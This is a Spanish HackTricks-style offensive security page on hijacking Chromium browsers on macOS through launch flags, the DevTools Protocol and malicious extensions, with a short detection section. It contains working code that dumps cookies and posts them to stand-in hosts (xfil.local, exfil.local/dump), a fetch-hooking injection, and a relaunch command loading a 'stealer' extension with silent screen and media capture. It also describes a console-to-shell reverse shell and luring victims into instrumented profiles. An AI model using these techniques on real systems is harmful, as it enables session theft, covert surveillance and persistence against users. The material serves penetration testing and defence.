# <span class="translation-source-anchor" id="macos-chromium-injection"></span>Inyección en Chromium para macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Información básica

Los navegadores basados en Chromium, como Google Chrome, Microsoft Edge, Brave, Arc, Vivaldi y Opera, utilizan los mismos argumentos de línea de comandos, archivos de preferencias e interfaces de automatización de DevTools. En macOS, cualquier usuario con acceso a la interfaz gráfica puede cerrar una sesión del navegador existente y volver a abrirlo con argumentos, extensiones o endpoints de DevTools arbitrarios que se ejecutan con los permisos del objetivo.

#### <span class="translation-source-anchor" id="launching-chromium-with-custom-flags-on-macos"></span>Iniciar Chromium con argumentos personalizados en macOS

macOS mantiene una única instancia de interfaz de usuario por perfil de Chromium, por lo que la instrumentación normalmente requiere cerrar el navegador a la fuerza (por ejemplo, con `osascript -e 'tell application "Google Chrome" to quit'`). Los atacantes suelen volver a iniciarlo mediante `open -na "Google Chrome" --args <flags>` para inyectar argumentos sin modificar el paquete de la aplicación. Envolver ese comando en un LaunchAgent del usuario (`~/Library/LaunchAgents/*.plist`) o en un enlace de inicio de sesión garantiza que el navegador manipulado se vuelva a iniciar después de reiniciar o cerrar sesión.

#### <span class="translation-source-anchor" id="--load-extension-flag"></span>Argumento `--load-extension`

El argumento `--load-extension` carga automáticamente extensiones sin empaquetar (rutas separadas por comas). Combínalo con `--disable-extensions-except` para bloquear las extensiones legítimas y hacer que solo se ejecute tu carga útil. Las extensiones maliciosas pueden solicitar permisos de gran impacto, como `debugger`, `webRequest` y `cookies`, para acceder a los protocolos de DevTools, modificar encabezados CSP, degradar HTTPS o exfiltrar datos de sesión en cuanto se inicia el navegador.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="--remote-debugging-port----remote-debugging-pipe-flags"></span>Argumentos `--remote-debugging-port` / `--remote-debugging-pipe`

Estos argumentos exponen el protocolo Chrome DevTools (CDP) a través de TCP o una canalización para que herramientas externas puedan controlar el navegador. Google observó un uso indebido generalizado de esta interfaz por parte de programas que roban información y, a partir de Chrome 136 (marzo de 2025), se ignoran estos argumentos para el perfil predeterminado, a menos que el navegador se inicie con un `--user-data-dir` no estándar. Esto aplica el cifrado vinculado a la aplicación a los perfiles reales, pero los atacantes aún pueden crear un perfil nuevo, inducir a la víctima a autenticarse en él (mediante phishing o asistencia durante el triaje) y recopilar cookies, tokens, estados de confianza del dispositivo, o registros de WebAuthn mediante CDP.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="--user-data-dir-flag"></span>Argumento `--user-data-dir`

Este argumento redirige todo el perfil del navegador (historial, cookies, datos de inicio de sesión, archivos de preferencias, etc.) a una ruta controlada por el atacante. Es obligatorio al combinar versiones modernas de Chrome con `--remote-debugging-port`, y también mantiene aislado el perfil manipulado para poder incorporar archivos `Preferences` o `Secure Preferences` preconfigurados que desactivan las alertas de seguridad, instalan extensiones automáticamente y cambian los esquemas predeterminados.

#### <span class="translation-source-anchor" id="--use-fake-ui-for-media-stream-flag"></span>Argumento `--use-fake-ui-for-media-stream`

Este argumento omite la solicitud de permiso para la cámara y el micrófono, de modo que cualquier página que invoque `getUserMedia` obtiene acceso de inmediato. Combínalo con argumentos como `--auto-select-desktop-capture-source="Entire Screen"`, `--kiosk` o comandos CDP `Browser.grantPermissions` para capturar audio y video en silencio, compartir el escritorio o superar las comprobaciones de permisos de WebRTC sin interacción del usuario.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="delivery--relaunch-patterns-seen-in-the-wild"></span>Patrones de entrega y relanzamiento observados en la práctica

El abuso de CDP suele ser una etapa de **pos-explotación** , más que la carga útil inicial. Una campaña reciente dirigida a desarrolladores de macOS utilizó una fase de compilación **`Run Script` de Xcode envenenada** (`PBXShellScriptBuildPhase`) para que el código se ejecutara solo cuando la víctima **compilara** el proyecto, y no al clonarlo o abrirlo. Tras esa primera ejecución, el malware también infectó otros árboles `.xcodeproj`, añadió hooks maliciosos de Git `pre-commit` y buscó más proyectos de Xcode en archivos ZIP.<sup>[[3]](#references)</sup>

Esto es importante para el abuso de Chromium porque el atacante no necesita modificar el binario del navegador. En su lugar, un agente de instalación de corta duración basado en una fase de compilación / `osascript` puede instalar un **envoltorio del navegador** (LaunchAgent, elemento de inicio de sesión, entrada en el Dock, lanzador de aplicación troyanizado, etc.) que vuelve a abrir el navegador legítimo con indicadores controlados por el atacante cada vez que el usuario lo inicia.<sup>[[3]](#references)</sup>

> [!TIP]
> En los equipos de desarrolladores, inspecciona los archivos `.pbxproj`, `.git/hooks/pre-commit` y los ZIP que contengan `.xcodeproj` en busca de comandos `curl`, `osascript`, `xxd` o `base64` anidados inesperados, o de lógica para volver a iniciar Chrome.

## <span class="translation-source-anchor" id="remote-debugging--devtools-protocol-abuse"></span>Abuso del protocolo de depuración remota y DevTools

Una vez que Chrome se reinicia con un `--user-data-dir` y un `--remote-debugging-port` dedicados, se puede conectar mediante CDP (por ejemplo, con `chrome-remote-interface`, `puppeteer` o `playwright`) y automatizar flujos de trabajo con privilegios elevados:

- **Robo de cookies/sesiones:** `Network.getAllCookies` y `Storage.getCookies` devuelven valores HttpOnly incluso cuando el cifrado App-Bound normalmente impediría el acceso al sistema de archivos, porque CDP le pide al navegador en ejecución que los descifre.
- **Manipulación de permisos:** `Browser.grantPermissions` y `Emulation.setGeolocationOverride` permiten eludir las solicitudes de acceso a la cámara o al micrófono (especialmente al combinarlos con `--use-fake-ui-for-media-stream`) o falsificar comprobaciones de seguridad basadas en la ubicación.
- **Inyección de pulsaciones de teclas/scripts:** `Runtime.evaluate` ejecuta JavaScript arbitrario en la pestaña activa, lo que permite robar credenciales, modificar el DOM o inyectar balizas de persistencia que sobreviven a la navegación.<sup>[[1]](#references)</sup>
- **Exfiltración en tiempo real:** `Network.webRequestWillBeSentExtraInfo` y `Fetch.enable` interceptan solicitudes y respuestas autenticadas en tiempo real sin tocar archivos del disco.

```javascript
import CDP from 'chrome-remote-interface';

(async () => {
  const client = await CDP({host: '127.0.0.1', port: 9222});
  const {Network, Runtime} = client;
  await Network.enable();
  const {cookies} = await Network.getAllCookies();
  console.log(cookies.map(c => `${c.domain}:${c.name}`));
  await Runtime.evaluate({expression: "fetch('https://xfil.local', {method:'POST', body:document.cookie})"});
  await client.close();
})();
```

Como Chrome 136 bloquea CDP en el perfil predeterminado, copiar y pegar el directorio existente de la víctima `~/Library/Application Support/Google/Chrome` en una ruta de preparación ya no permite obtener cookies descifradas. En su lugar, manipula al usuario para que se autentique dentro del perfil instrumentado (por ejemplo, durante una sesión de soporte «útil») o captura los tokens MFA en tránsito mediante hooks de red controlados por CDP.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="xcsset-style-cdp-backdoor-chain"></span>Cadena de puerta trasera CDP al estilo XCSSET

Un patrón práctico de malware es:

1. Reiniciar el implante o envoltorio en espacio de usuario cada vez que se inicie Chrome.
2. Iniciar el navegador legítimo con `--remote-debugging-port=<port>` y, en Chrome 136+, normalmente también con un `--user-data-dir=<dir>` emparejado que no sea el predeterminado.
3. Iniciar un proceso auxiliar que se conecte al WebSocket CDP local y registre un hook previo al documento con `Page.addScriptToEvaluateOnNewDocument`.<sup>[[2]](#references)</sup>

Ese proceso auxiliar puede inyectar JavaScript **antes** de que se ejecute el código del sitio, lo que resulta ideal para interceptar `window.fetch`, `XMLHttpRequest`, proveedores de monederos o flujos de autocompletado sin modificar archivos en el disco.<sup>[[3]](#references)</sup>

```javascript
await Page.enable();
await Runtime.enable();
await Page.addScriptToEvaluateOnNewDocument({
  source: `
    const oldFetch = window.fetch;
    window.fetch = async (...args) => {
      console.log('__HT__' + JSON.stringify(args[0]));
      return oldFetch(...args);
    };
  `
});
Runtime.consoleAPICalled(({args}) => { /* helper parses __HT__ */ });
```

Una variante más potente convierte el navegador en un **puente de comandos al equipo anfitrión**: el JavaScript inyectado emite un `console.log` con delimitadores; el proceso auxiliar local supervisa `Runtime.consoleAPICalled`, elimina el marcador, ejecuta el resto mediante el shell del equipo anfitrión (por ejemplo, `exec.Command` de Go) y devuelve stdout/stderr por el WebSocket del atacante. Esto convierte la ejecución de scripts a nivel de pestaña en una shell inversa casi sin archivos.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="extension-based-injection-via-debugger-api"></span>Inyección mediante extensiones a través de la API del depurador

La investigación de 2023 «Chrowned by an Extension» demostró que una extensión maliciosa que usa la API `chrome.debugger` puede conectarse a cualquier pestaña y obtener los mismos privilegios de DevTools que `--remote-debugging-port`.<sup>[[6]](#references)</sup> Eso rompe las suposiciones originales de aislamiento (las extensiones permanecen en su contexto) y permite:

- El robo silencioso de cookies y credenciales mediante `Network.getAllCookies`/`Fetch.getResponseBody`.
- Modificar los permisos de sitios (cámara, micrófono, geolocalización) y eludir las pantallas intersticiales de seguridad, lo que permite que páginas de phishing se hagan pasar por cuadros de diálogo de Chrome.
- Manipular en el propio dispositivo las advertencias TLS, las descargas o las solicitudes de WebAuthn mediante la ejecución programática de `Page.handleJavaScriptDialog`, `Page.setDownloadBehavior` o `Security.handleCertificateError`.

Carga la extensión con `--load-extension`/`--disable-extensions-except` para que no se requiera interacción del usuario. Un script de fondo mínimo que aprovecha la API maliciosamente tendría este aspecto:

```javascript
chrome.tabs.onUpdated.addListener((tabId, info) => {
  if (info.status !== 'complete') return;
  chrome.debugger.attach({tabId}, '1.3', () => {
    chrome.debugger.sendCommand({tabId}, 'Network.enable');
    chrome.debugger.sendCommand({tabId}, 'Network.getAllCookies', {}, (res) => {
      fetch('https://exfil.local/dump', {method: 'POST', body: JSON.stringify(res.cookies)});
    });
  });
});
```

La extensión también puede suscribirse a los eventos `Debugger.paused` para leer variables de JavaScript, modificar scripts insertados en línea o establecer puntos de interrupción personalizados que persistan tras la navegación. Como todo se ejecuta dentro de la sesión gráfica del usuario, no se activan Gatekeeper ni TCC, lo que hace que esta técnica sea ideal para el malware que ya logró ejecutarse en el contexto del usuario.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="detection--hunting"></span>Detección y búsqueda de amenazas

- Genera una alerta si se inician navegadores Chromium con `--remote-debugging-port`, `--remote-debugging-pipe` o un `--user-data-dir` sospechoso, especialmente si el proceso principal es `bash`, `sh`, `osascript`, `xcodebuild` o un proceso auxiliar de LaunchAgent.
- Busca cadenas breves en las que un proceso auxiliar abra un WebSocket CDP local, registre `Page.addScriptToEvaluateOnNewDocument` y luego establezca una conexión WebSocket/HTTPS saliente de larga duración.
- Busca puentes entre la consola y la shell correlacionando la actividad del navegador `Runtime.consoleAPICalled` con shells secundarias o procesos auxiliares que ejecuten comandos proporcionados por el atacante.
- En los Mac de desarrolladores, revisa las entradas `.pbxproj` `PBXShellScriptBuildPhase`, los hooks de Git `pre-commit`, los relanzadores del Dock o de inicio de sesión y los proyectos de Xcode incluidos en archivos ZIP para detectar la instalación de envoltorios de navegador.

```bash
ps auxww | rg 'Chrome|Brave|Edge.*(--remote-debugging-port|--remote-debugging-pipe|--user-data-dir)'
lsof -nP -iTCP -sTCP:LISTEN | rg 'Chrome|Brave|Edge'
find ~/Library/LaunchAgents /Library/LaunchAgents -name '*.plist' -exec plutil -p {} \; 2>/dev/null | rg 'remote-debugging|Google Chrome|Brave|Edge'
rg -n 'PBXShellScriptBuildPhase|curl|osascript|xxd|base64' ~/Code --glob '*.pbxproj'
```

### <span class="translation-source-anchor" id="tools"></span>Herramientas

- [https://github.com/breakpointHQ/snoop](https://github.com/breakpointHQ/snoop) - Automatiza el inicio de Chromium con extensiones que contienen cargas útiles y ofrece hooks interactivos de CDP.
- [https://github.com/breakpointHQ/VOODOO](https://github.com/breakpointHQ/VOODOO) - Herramienta similar, centrada en la interceptación del tráfico y la instrumentación del navegador para operadores de macOS.
- [https://github.com/cyrus-and/chrome-remote-interface](https://github.com/cyrus-and/chrome-remote-interface) - Biblioteca de Node.js para crear scripts que analicen volcados del Chrome DevTools Protocol (cookies, DOM, permisos) una vez que haya una instancia activa con `--remote-debugging-port`.

### <span class="translation-source-anchor" id="example"></span>Ejemplo

```bash
# Launch an instrumented Chrome profile listening on CDP and auto-granting media/capture access
osascript -e 'tell application "Google Chrome" to quit'
open -na "Google Chrome" --args \
  --user-data-dir="$TMPDIR/chrome-privesc" \
  --remote-debugging-port=9222 \
  --load-extension="$PWD/stealer" \
  --disable-extensions-except="$PWD/stealer" \
  --use-fake-ui-for-media-stream \
  --auto-select-desktop-capture-source="Entire Screen"

# Intercept traffic
voodoo intercept -b chrome
```

Encuentra más ejemplos en los enlaces de herramientas.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Chrome DevTools Protocol: dominio Runtime](https://chromedevtools.github.io/devtools-protocol/v8/Runtime/)
- [2] [Chrome DevTools Protocol: dominio Page](https://chromedevtools.github.io/devtools-protocol/tot/Page/)
- [3] [El asesino de Xcode regresa: análisis en profundidad de la versión más reciente de XCSSET - Unit 42](https://unit42.paloaltonetworks.com/xcsset-v40-malware-analysis/)
- [4] [Ron Masas (@RonMasas) en X](https://twitter.com/RonMasas/status/1758106347222995007)
- [5] [Cambios en los conmutadores de depuración remota para mejorar la seguridad - Chrome para desarrolladores](https://developer.chrome.com/blog/remote-debugging-port)
- [6] [Coronado por una extensión: abuso del protocolo Chrome DevTools mediante la API Debugger (arXiv:2305.11506)](https://arxiv.org/abs/2305.11506)

{{#include ../../../banners/hacktricks-training.md}}
